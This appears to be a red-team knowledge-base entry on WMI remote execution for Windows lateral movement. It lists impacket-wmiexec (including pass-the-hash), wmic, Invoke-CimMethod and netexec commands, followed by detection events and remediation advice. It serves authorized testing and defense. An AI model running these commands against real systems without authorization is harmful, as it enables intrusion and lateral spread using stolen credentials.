---
id: LM-WMI-EXEC
title: "WMI Remote Execution"
category: lateral-movement
attack: ["T1047"]
platforms: ["windows", "ad"]
tags: ["wmi", "dcom", "impacket", "wmiexec", "rpc"]
tools: ["impacket", "netexec", "powershell", "wmic"]
risk: medium
---
# WMI Remote Execution

> **ATT&CK:** T1047 · **Category:** Lateral Movement · **Platforms:** windows, ad · **OPSEC risk:** medium

## Overview

Windows Management Instrumentation (WMI) allows remote command execution over DCOM/RPC (TCP 135 plus dynamic high ports) via the Win32_Process.Create method. On an engagement you use impacket-wmiexec, native Invoke-CimMethod, or wmic to run commands on a target where you hold admin credentials or an NT hash. It is favored because it is quieter than PsExec — no Windows service is created and no binary is dropped to a share — while still giving reliable command execution and a semi-interactive shell.

## Commands

```bash
# Semi-interactive shell over WMI; commands run via Win32_Process.Create, output read back from ADMIN$.
impacket-wmiexec <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET>
# Same via Pass-the-Hash.
impacket-wmiexec -hashes :<HASH> <DOMAIN>/<USER>@<TARGET>
# Native (deprecated but still widely present) one-shot remote execution.
wmic /node:<TARGET> /user:<DOMAIN>\<USER> /password:'<PASSWORD>' process call create "cmd.exe /c <COMMAND>"
# Modern PowerShell CIM equivalent of Win32_Process.Create over an explicit CIM session.
Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine='cmd.exe /c <COMMAND>'} -CimSession (New-CimSession -ComputerName <TARGET> -Credential $cred)
# Run a command via WMI using NetExec's wmiexec execution method.
netexec smb <TARGET> -u <USER> -p '<PASSWORD>' --exec-method wmiexec -x "whoami"
```

## Detection & OPSEC

Moderately detectable and quieter than PsExec — no 7045 service-install event. The defining artifact is the WMI provider host wmiprvse.exe spawning cmd.exe/powershell, visible in Event 4688 (process creation with command line) where wmiprvse.exe is the parent — a high-fidelity detection. Also expect 4624 logon type 3 for the auth, and entries in Microsoft-Windows-WMI-Activity/Operational (e.g. 5857 provider load, 5860/5861 for temporary/permanent event consumer activity). impacket-wmiexec writes command output to a file on ADMIN$, generating 5140/5145 share-access events. Network sensors see RPC on 135 plus dynamic DCOM ports.

## Remediation

Alert on wmiprvse.exe spawning command interpreters (cmd.exe, powershell.exe, script hosts) via 4688 with command-line logging enabled — this catches most WMI exec regardless of tool. Enable the WMI-Activity/Operational log and forward it to a SIEM, and watch for suspicious permanent event-consumer bindings (5861). Restrict RPC/DCOM (135 and the dynamic range) between endpoints with host firewalls and network segmentation so only management hosts can reach WMI. Enforce LAPS, least privilege, and a tiered-admin model to prevent credential/hash reuse, add privileged accounts to Protected Users, and deploy EDR with WMI lateral-movement detections.

## References

- https://attack.mitre.org/techniques/T1047/
- https://github.com/fortra/impacket
- https://book.hacktricks.xyz/windows-hardening/lateral-movement/wmiexec

